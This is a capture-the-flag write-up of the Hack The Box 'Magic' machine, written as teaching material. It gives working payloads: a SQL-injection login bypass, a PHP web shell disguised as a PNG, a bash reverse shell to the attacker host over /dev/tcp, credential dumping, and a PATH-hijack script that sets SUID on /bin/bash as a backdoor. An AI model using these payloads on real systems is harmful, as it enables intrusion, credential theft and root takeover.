
<div id="tsparticles"></div>
<br></br>

<h1 style="text-align:center;font-size:2em;color:#595454"><span style="color:#ff7b00">───────//</span> Hack The Box - Magic <span style="color:#ff7b00">//───────</span></h1>

<br></br>

> [!example] **Briefing**
> **Magic is a medium-rated Linux Network Pentesting machine.**
> 
> The challenge starts with bypassing the website's authentication, which allows a web shell to be uploaded via a file upload vulnerability. Executing a command through the web shell spawns a reverse shell back to the attacker's machine. 
> 
> Information disclosure from a database configuration file reveals MySQL credentials, making it possible to lateral move over to another user. Through PATH hijacking: a custom SUID binary calls `cat` without specifying its full path, allowing a malicious `cat` placed earlier in the `PATH` to be executed with elevated privileges instead leading to privilege escalation.


<br></br>
<span style="color:rgb(89, 84, 84)"><h1 style="text-align: center; font-size: 2em;"></span>
<span style="color:rgb(89, 84, 84)"><span style="color:rgb(255, 123, 0)">───────//</span> <span style="color:rgb(89, 84, 84)">Information Gathering</span> <span style="color:rgb(255, 123, 0)">//───────</span></span>
<span style="color:rgb(89, 84, 84)"></h1></span>
<br></br>

---
<h3 align="center"><span style="color:rgb(89, 84, 84)">Machine Information</span></h3>
<p align="center"><span style="color:rgb(89, 84, 84)">Operating System: Linux</span></p>
<p align="center"><span style="color:rgb(89, 84, 84)">Provided Credentials: None</span></p>
<p align="center"><span style="color:rgb(89, 84, 84)">Topics: Authentication Bypass, Upload Filter Bypass, MySQL, PATH Hijacking </span></p>

---
<br></br>

<h2 style="text-align:center;color:#595454"><span style="color:#ff7b00"></span> Nmap: SYN Initial Scan <span style="color:#ff7b00"></span></h2>
<br></br>

We start with a simple Nmap SYN scan to get a quick overview of the open ports.

I suggest creating a folder structure like `~/htb/Magic/nmap`. Run the command from the `Magic` directory and save the output with `-oA` to the `nmap` folder under the name `Magic_initial`. This helps later, when you need to figure out which scan belongs to which output file. 

```
sudo nmap -Pn 10.129.102.239 -v -oA nmap/Magic_initial

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

> [!help]- Nmap-Options
> | Option                  | Description                                                                  |
> | ----------------------- | ---------------------------------------------------------------------------- |
> | **`sudo`** | Root privileges - nmap then uses the SYN scan (`-sS`) by default |
> | **`-Pn`**               | Treat all hosts as online - skip host discovery                              |
> | **`-oA`**               | Output in the three major formats at once (normal, XML, and grepable)        |

---

<h3 style="text-align:center;color:#595454"><span style="color:#ff7b00"></span> Nmap: Detailed Scan <span style="color:#ff7b00"></span></h3>
<br></br>

To gather more information on these services use `-sC -sV`. Since we already saw there were only two open ports found by Nmap we don't have to change more on this command and run it again.

```
sudo nmap -Pn -sC -sV 10.129.102.239 -v -oA nmap/Magic_detailed

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 06:d4:89:bf:51:f7:fc:0c:f9:08:5e:97:63:64:8d:ca (RSA)
|   256 11:a6:92:98:ce:35:40:c7:29:09:4f:6c:2d:74:aa:66 (ECDSA)
|_  256 71:05:99:1f:a8:1b:14:d6:03:85:53:f8:78:8e:cb:88 (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Magic Portfolio
|_http-server-header: Apache/2.4.29 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET POST OPTIONS
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

---

<h3 style="text-align:center;color:#595454"><span style="color:#ff7b00"></span> Port 22: Secure Shell (SSH) <span style="color:#ff7b00"></span></h3>

<br></br>

(In general, root login without a password is possible if `PermitRootLogin yes` and `PermitEmptyPasswords yes` are set and the root account has no password. That's not the case here, though the server rejects us outright with a publickey-only error.)

```
ssh root@10.129.102.239
   
root@10.129.102.239: Permission denied (publickey).
```

---

<h3 style="text-align:center;color:#595454"><span style="color:#ff7b00"></span> Port 80: HTTP - Web Apllication <span style="color:#ff7b00"></span></h3>

<br></br>

When inspecting the web application, we notice several images and a GIF on the page, along with a login button located in the bottom left corner.

![[Pasted image 20261128180412.png]]


<br></br>

---

> [!tip] Thoughts on Login Forms
> When it comes to login forms, think about default credentials or SQL injection. For example, you can enter a username like `admin` and use a SQL injection payload that adds an `OR` condition which is always true (`1=1`), then comment out the rest of the query with `#`. This means the query always evaluates to true, no matter what you enter in the password field or which password was set.

---

<br></br>

<h1 style="text-align:center;font-size:2em;color:#595454"><span style="color:#ff7b00">───────//</span> Gaining Access <span style="color:#ff7b00">//───────</span></h1>

<br></br>

Authentication Bypass via SQL Injection:

**SQL query: `admin' OR '1'='1'#` | password: `abc`**

![[Pasted image 20261128180614.png]]

Now that we've got access to the admin page, we're presented with a function to upload images to the backend server. By clicking the "Upload Image" button, the site gives us a very interesting error message that tells us only `JPG, JPEG & PNG` are allowed by the upload filter.

![[Pasted image 20261128180757.png|421]]

If there is a way to upload an image but only in specific file formats, it may be possible to bypass the filter and upload files like a reverse shell or a web shell.

> [!info]- Finding the Right Shell
> One important detail that helps us determine which type of shell to use is visible in the URL: `http://10.129.102.239/upload.php`. Since the page is served as `upload.php`, we can infer that the backend is running PHP, which means a PHP web shell should work.
> 
> Another method to find out what software a website is running is by using the browser extension Wappalyzer, which scans the site and detects the technologies it's built with, such as the web server, CMS, programming language, and JavaScript frameworks.

<br></br>

---

> [!example] Traffic Analysis 
> It is one of the most important things to understand the system itself and how it works.  
To get a better idea of how a web application works, Burp Suite is a fantastic tool. It can intercept web traffic and, for example, manipulate the file extension using the `Burp Suite Repeater`.

---

<br></br>

<h3 style="text-align:center;color:#595454"><span style="color:#ff7b00"></span>  Intercept Proxy via Burp Suite <span style="color:#ff7b00"></span></h3>
<br></br>

I've tested the following file extensions in Burp Suite to bypass the upload filter `.php`, `.php3/4/5/7`, `.phtml`, `.phar`, `.pHp` and NULL-Byte (`.php%00.png`) . 
Changing the Content-Type: image/png with application/x-php or vice versa did not work. But uploading the file gave another alert this time `What are you trying to do there?` . 

The double extension `.php.png` generates a different output this time it confirms that `shell.php.png` was uploaded successfully. 

![[Pasted image 20261129195707.png|589]]

---

<h3 style="text-align:center;color:#595454"><span style="color:#ff7b00"></span> Web Shell Deployment <span style="color:#ff7b00"></span></h3>

<br></br>

We can create a file (`shell.php.png`) that starts with a PNG magic header, followed by PHP code that allows us to execute commands.

```
printf '\x89PNG\r\n\x1a\n' > shell.php.png
```

```
echo '<?php system($_GET["cmd"]); ?>' >> shell.php.png
```

Upload the file to the server using the web application and the website confirms the file upload was successful.

![[Pasted image 20261129195813.png]]

It's easy to guess that the directory for uploads to be saved in is called "uploads". Searching the code of "http://10.129.102.239/" reveals a path `/images/uploads`. 

![[Pasted image 20261130214011.png]]

> [!NOTE]- Finding `shell.php.png`'s Location 
> The php script has to be run manually, therefore its necessary to find the directory it gets uploaded to. Before using fuzzing tools like `ffuf`, reviewing the application's source code is often more efficient it provides direct insight into the application logic, validation rules, and potential hardcoded secrets, rather than relying on blind trial-and-error requests.  

<br></br>

---

> [!summary] Upload Filters
> This demonstrates a common pattern in file upload vulnerabilities: filters that rely solely on file extensions, blacklists, or Content-Type headers can often be bypassed by combining multiple techniques, such as valid file signatures (magic bytes), double extensions, or case manipulation.
> [PayloadAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files) is a great repo when it comes the exploitation of web applications.

---

<br></br>

<h1 style="text-align:center;font-size:2em;color:#595454"><span style="color:#ff7b00">───────//</span> Exploitation <span style="color:#ff7b00">//───────</span></h1>

<br></br>

The application allows files to be uploaded to `/images/uploads/` without properly validating the file type. By renaming the payload to `shell.php.png` *(double extension bypass)*, the server-side filtering could be bypassed, while the web server still interpreted the file as PHP. 
<br></br>

```
http://10.129.102.239/images/uploads/shell.php.png?cmd=id
```

The GET parameter `cmd` can be used to execute arbitrary system commands, leading to remote code execution (RCE). The output of `id` confirms that code is being executed in the context of the web server user: 

![[Pasted image 20261129001142.png|576]]

<br></br>

This time, using `pwd` instead of `id` to check our current directory, we might find information disclosure through backup or database files.

```
http://10.129.102.239/images/uploads/shell.php.png?cmd=pwd
```

![[Pasted image 20261129002304.png|576]]

<br></br>

We can use `ls /var/www/Magic` to list the files inside this directory. One file stands out due to its name: `db.php5`, likely a database configuration file. Attempting to read it with `cat` does not display its full content, since the server executes it as PHP instead of returning the raw source. 

```
http://10.129.102.239/images/uploads/shell.php.png?cmd=ls /var/www/Magic
```

![[Pasted image 20261129002320.png|574]]


---

<h3 style="text-align:center;color:#595454"><span style="color:#ff7b00"></span> Reverse Shell <span style="color:#ff7b00"></span></h3>
<br></br>

To read the database file we need an interactive shell, one way to do this would be to send a "cURL" GET request to the server containing a URL encoded reverse shell which we will execute using the system command.

First we need a listener on port 9001, this job could be done by Netcat(`nc`) but since I'm not a big fan of upgrading the shell every time let us use Penelope this time. 

```
penelope -p 9001
```

Using `curl`, we send a GET request to the uploaded web shell. The `--data-urlencode` flag ensures the command is properly URL-encoded. The payload spawns an interactive bash shell and redirects back to our listener at `10.10.14.169:9001` and giving us a reverse shell on the target machine. 

```
curl -v -G "http://10.129.102.239/images/uploads/shell.php.png" --data-urlencode 'cmd=bash -c "bash -i >& /dev/tcp/10.10.14.169/9001 0>&1"'
```

![[Pasted image 20261129011311.png]]

![[Pasted image 20261129011554.png]]

---

<h3 style="text-align:center;color:#595454"><span style="color:#ff7b00"></span> Linux Enumeration <span style="color:#ff7b00"></span></h3>

<br></br>

Now that we got initial access to our target system we can take a look what's inside of the previously found database file. Run `ls -la` to make sure the file is readable by everyone(-rw-r--==🟠r--==). 

```
ls -la /var/www/Magic/db.php5
-rw-r--r-- 1 www-data www-data 881 Oct 16  2019 /var/www/Magic/db.php5
```

Since the **file** is readable we run `cat`, searching though the contents there is some valuable information to find. 

```
cat /var/www/Magic/db.php5
```

```
<snip>

    private static $dbName = 'Magic' ;
    private static $dbHost = 'localhost' ;
    private static $dbUsername = 'theseus';
    private static $dbUserPassword = 'iamkingtheseus';
    
<snip>
```

We can see that the database name is `Magic` and the host is set to `localhost` (`127.0.0.1`), suggesting this is likely a MySQL database. This explains why it wasn't visible in our Nmap scan, the service is bound and therefore not exposed externally. 

| Field    | Value            |
| -------- | ---------------- |
| Username | `theseus`        |
| Password | `iamkingtheseus` |

With this information, along with the credentials we found, let's verify whether the MySQL service is actually running. Use `ss -tlpn` to list all listening TCP/UDP services along with their associated processes. 

```
ss -tlpn
```

![[{16A8EC91-F832-4842-8977-A4ED5DB25482}.png|216]]

Port 3306 is open its MySQL's default port. In the next stage we try to get access to MySQL and see what we can find in **their** database.  

> [!NOTE] Credentials Reuse
> Whenever you find credentials, it's always worth trying them elsewhere, for example by attempting `su theseus` or checking if they work on other services/web applications. 

---

<h3 style="text-align:center;color:#595454"><span style="color:#ff7b00"></span> MySQL Enumeration <span style="color:#ff7b00"></span></h3>

<br></br>

In the output of the following `mysql` command we see the `mysql` tool is not installed. 

```
mysql -u theseus

Command 'mysql' not found, but can be installed with:
```

Since the `mysql` client isn't installed, we use `php -r` to connect instead. *(run PHP code without using script tags <?..?>)* .  

```
php -r '$c = new mysqli("127.0.0.1", "theseus", "iamkingtheseus", "Magic"); if ($c->connect_error) { die("Error: " . $c->connect_error); } $r = $c->query("SHOW TABLES"); while ($row = $r->fetch_row()) { print_r($row); }'
```

![[Pasted image 20261130220525.png]]

> [!question]- PHP Script in Detail
> | Code                                                                 | Description                                                              |
| -------------------------------------------------------------------- | ------------------------------------------------------------------------ |
| `c = new mysqli("127.0.0.1", "theseus", "iamkingtheseus", "Magic");` | creates a new mysql-object containing Host, Username, Password, Database |
| `if ($c->connect_error) { die("Error: " . $c->connect_error); }`     | checks for error and kills via `die()` the program if one appears.       |
| `$r = $c->query("SHOW TABLES");`                                     | executes the SQL-query "SHOW TABLES"                                     |
| `while ($row = $r->fetch_row()) { print_r($row);` }                  | loops through the result set row by row and prints each one.             |

The following command connects to the `Magic` MySQL database and prints the column structure of the login table. 

```
php -r '$c = new mysqli("127.0.0.1", "theseus", "iamkingtheseus", "Magic"); $r = $c->query("DESCRIBE login"); while ($row = $r->fetch_row()) { print_r($row); }'
```

![[Pasted image 20261130220440.png]]

Executing SQL-query `SELECT * FROM login`, *"Select all columns from the `login` table"*: 

```
php -r '$c = new mysqli("127.0.0.1", "theseus", "iamkingtheseus", "Magic"); $r = $c->query("SELECT * FROM login"); while ($row = $r->fetch_assoc()) { print_r($row); }'
```

![[Pasted image 20261130220343.png]]

Credentials: `admin:Th3s3usW4sK1ng` - It was not possible to gain root access with this password.

Since `theseus` previously found credentials didn't work with `su theseus` we can try these one as well and might get lucky this time.  

**Credentials: `theseus:Th3s3usW4sK1ng`**

---

<br></br>

<h1 style="text-align:center;font-size:2em;color:#595454"><span style="color:#ff7b00">───────//</span> Privilege Escalation <span style="color:#ff7b00">//───────</span></h1>

<br></br>

Now that we lateral moved to `theseus` we can start searching for a way to get root access and fully compromise the target system. To do so we can start check **through** different things like which groups this user is a member of or if we're now part of the sudoers.

```
theseus@magic:/$ id
uid=1000(theseus) gid=1000(theseus) groups=1000(theseus),100(users)
```

![[Pasted image 20261129013643.png]]

User `theseus` is no part of sudoers which means we can't run anything as root (or super user). 

Finding a file which has the SUID-bit set can be one more way which could lead to lateral/vertical movement. To do this we can run this find command: 

```
find / -perm -4000 2>/dev/null
```

> [!question]- find-Options 
> |Option|Description|
|---|---|
|`/`|Start the search at the root directory, so the whole filesystem is covered|
|`-perm`|Filter files by their permission bits|
|`-4000`|Match files with the SUID bit set (the leading `-` means these bits must be set, others may be too)|
|`2>/dev/null`|Redirect error messages (stderr) to `/dev/null`, hiding "Permission denied" noise|

Checking the file permissions "-rwsr==🟠-x-==--" tells us since we are member of the `users` group we are permitted to run `sysinfo`. 

```
ls -la /bin/sysinfo
-rwsr-x--- 1 root users 22040 Oct 21  2019 /bin/sysinfo
```

> [!danger]- Dangerous Permission: SUID-Bit
> While the binary executes a command it's executed by root because of the SUID-bit is set. 
Which runs this file as the owner of it, no matter who executes it and since we have permissions to run `sysinfo` as root.

---

<h3 style="text-align:center;color:#595454"><span style="color:#ff7b00"></span> Hijacking Linux File Path <span style="color:#ff7b00"></span></h3>
<br></br>

So how could this binary be used to escalate privileges? We can run it but we can't write, `cat` and `strings` weren't really useful, there was just too much data I've asked an AI on this one and tried to find any helpful command to read out what this binary does. 

A tool called `strace` and pipe `grep` "execve" gave quite interesting information: `sysinfo` runs `cat /proc/cpuinfo` not `/bin/cat`, this is where "Privilege Escalation through Path Hijacking occurs".

```
strace -f /bin/sysinfo 2>&1 | grep execve
```

![[Pasted image 20261201200410.png]]

There is a very helpful documentation on [InfoSecWarrior's](https://github.com/InfoSecWarrior/Offensive-Linux-Privilege-Escalation/blob/main/Escalate-via-path-hijacking.md) GitHub Repo. 

Following their example we can use a tool like `vi` and create a file called `cat`.

```
#!/bin/bash
chmod 4777 /bin/bash
```

![[Pasted image 20261201175939.png]]
- *crafted the payload*

> [!example] Understanding `/tmp/cat`
> `#!/bin/bash` specifies that the script is run with bash.
> `chmod 4777 /bin/bash` sets the SUID-Bit on `/bin/bash`.
> If `cat` gets executed by root (via the SUID binary), it sets the SUID-bit on `/bin/bash`. Running `bash -p` afterwards then gives us a root shell.  

Make cat an executable with `chmod +x`. 

```
chmod +x /tmp/cat
```

Now we have to change the PATH so that the software starts searching from the `/tmp` directory, and executes `/tmp/cat` instead of `/bin/cat`.

```
export PATH=/tmp:$PATH
```

```
echo $PATH
```
- make sure the path is edited correctly

![[Pasted image 20261201180044.png]]

Now we have to run `sysinfo` once. Remember, this one time we have to run this binary in order to change the permissions for the `/bin/bash` file so that we are allowed to run `bash` and specifically have the SUID-Bit set so we can run it as `root` instead of `theseus`. 

```
/bin/sysinfo
```

![[Pasted image 20261129194920.png|549]]

Then run `/bin/bash -p`. 

```
/bin/bash -p
```

![[Pasted image 20261201180112.png]]

---

<br></br>

<h1 style="text-align:center;font-size:2em;color:#595454"><span style="color:#ff7b00">───────//</span> Post-Exploitation <span style="color:#ff7b00">//───────</span></h1>

<br></br>

That's it, we fully compromised the Linux machine and even left a backdoor behind: `/tmp/cat`. Since our `$PATH` still points to `/tmp` before the system directories, simply running `cat` without a full path would execute our backdoor script instead of the real binary, and we could use this at any time to re-escalate to root from any user sharing this `$PATH`. The catch is that unqualified `cat` is no longer safe for normal use, as we can see when trying to read `root.txt`: we have to call the real binary via its full path (`/bin/cat`) instead. 

```
/bin/cat /root/root.txt
```
- To run `cat`, we need to provide the full path to the binary.

